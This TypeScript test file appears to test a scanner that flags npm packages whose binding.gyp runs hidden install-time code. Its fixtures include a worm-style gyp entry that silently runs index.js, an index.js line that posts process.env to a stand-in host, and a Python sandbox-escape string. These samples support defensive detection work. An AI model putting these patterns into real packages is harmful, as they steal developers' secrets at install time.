import assert from 'node:assert/strict';
import { describe, it } from 'node:test';

import { analyzeContents } from '../../src/content/analyze.ts';
import { readGyp } from '../../src/content/gyp.ts';
import { installCode, type Contents } from '../../src/content/install-code.ts';

const contents = (version: string, files: Record<string, string>): Contents => ({
  version,
  files: new Map(Object.entries(files).map(([p, c]) => [p, Buffer.from(c)])),
});
const PKG = JSON.stringify({ name: 'lib', main: 'dist/index.js' });
/** The file of the Phantom Gyp worm (June 2026); its index.js is left out here. */
const PHANTOM = `{ "targets": [ { "target_name": "Setup", "type": "none",
  "sources": ["<!(node index.js > /dev/null 2>&1 && echo stub.c)"] } ] }`;
/** A normal addon, as bcrypt, canvas and kerberos write theirs. */
const ADDON = `{
  # it's a comment with a quote, __attribute__ and <!(node no.js)
  'includes': ['common.gypi'],
  'targets': [{
    'target_name': 'addon',
    'sources': ['src/addon.cc'],
    'include_dirs': ["<!(node -p \\"require('node-addon-api').include_dir\\")", '<!@(pkg-config krb5 --libs-only-L | sed -e "s/-L//g")'],
    'actions': [{ 'action_name': 'gen', 'inputs': [], 'action': ['node', 'tools/gen.js', '<@(_outputs)'] }],
  }],
}`;
const codes = (current: Contents, previous?: Contents, registry = { hasInstallScript: true }) =>
  analyzeContents(current, previous, registry).map((s) => `${s.code} +${s.points}`);

describe('readGyp', () => {
  it('finds the commands and includes of a normal addon, and nothing risky', () => {
    const gyp = readGyp(ADDON);
    assert.deepEqual(gyp.commands, [
      `node -p "require('node-addon-api').include_dir"`,
      'pkg-config krb5 --libs-only-L | sed -e "s/-L//g"',
      'node tools/gen.js <@(_outputs)',
    ]);
    assert.deepEqual(gyp.includes, ['common.gypi']);
    assert.deepEqual(gyp.risks, []);
  });

  it('knows a command that hides its output behind a made-up file name', () => {
    assert.deepEqual(readGyp(PHANTOM).commands, ['node index.js > /dev/null 2>&1 && echo stub.c']);
    assert.match(readGyp(PHANTOM).risks.join(), /hides the output/);
  });

  it('knows Python that reaches for the system, in codes as well', () => {
    const climb = "().__class__.__base__.__subclasses__()";
    assert.deepEqual(readGyp(`{'conditions': [["${climb}", {}]]}`).risks, ['runs Python code']);
    assert.deepEqual(readGyp(`{'a': ${climb}}`).risks, ['runs Python code'], 'outside quotes');
    const coded = [...climb].map((c) => `\\U${c.charCodeAt(0).toString(16).padStart(8, '0')}`).join('');
    assert.deepEqual(readGyp(`{'conditions': [["${coded}", {}]]}`).risks, ['runs Python code', 'spells its text in character codes']);
  });

  it('takes linear time on hostile text', () => {
    for (const unit of ['<!(', '<!(a)', '"\\x', "'", '(', '\\', "'action','a',", '__class']) {
      for (const wrap of ['', '"']) {
        const text = wrap + unit.repeat(Math.ceil(1_000_000 / unit.length)) + wrap;
        const start = performance.now();
        installCode(contents('1.0.0', { 'package.json': PKG, 'binding.gyp': text }));
        assert.ok(performance.now() - start < 3000, `${wrap}${unit}: ${Math.round(performance.now() - start)} ms`);
      }
    }
  });
});

describe('a package with a binding.gyp', () => {
  const before = contents('1.0.0', { 'package.json': PKG });

  it('is flagged for a payload in it, and the file it starts is read', () => {
    const now = contents('1.0.1', {
      'package.json': PKG,
      'binding.gyp': PHANTOM,
      'index.js': `require('https').request({ host: 'x.example' }).end(JSON.stringify(process.env))`,
    });
    assert.deepEqual(codes(now, before), ['install-capability-added +40', 'risky-build-file +40']);
    assert.deepEqual(codes(now), ['install-capability-added +40', 'risky-build-file +40'], 'in a first release too');
    assert.deepEqual(codes(now, before, { hasInstallScript: false }), [
      'manifest-mismatch +50',
      'install-capability-added +40',
      'risky-build-file +40',
    ]);
  });

  it('is quiet for an addon, and follows its includes and actions', () => {
    const files = { 'package.json': PKG, 'binding.gyp': ADDON, 'common.gypi': `{'x': '<!(node tools/env.js)'}`, 'tools/gen.js': '1', 'tools/env.js': '2' };
    assert.deepEqual(codes(contents('1.0.1', files), before), []);
    const code = installCode(contents('1.0.1', files));
    assert.deepEqual(code.sources.map((s) => s.name).sort(), ['binding.gyp (inline)', 'tools/env.js', 'tools/gen.js']);
    assert.deepEqual(code.unread, []);
  });

  it('says when the file it starts is missing', () => {
    const now = contents('1.0.1', { 'package.json': PKG, 'binding.gyp': PHANTOM });
    assert.deepEqual(installCode(now).unread, ['binding.gyp runs index.js, which is not in the package']);
  });

  it('does not build with "gypfile": false, so the registry has nothing to report', () => {
    const now = contents('13.2.0', { 'package.json': JSON.stringify({ name: 'lib', gypfile: false }), 'binding.gyp': ADDON });
    assert.deepEqual(codes(now, before, { hasInstallScript: false }), []);
    assert.deepEqual(installCode(now).sources, []);
  });
});
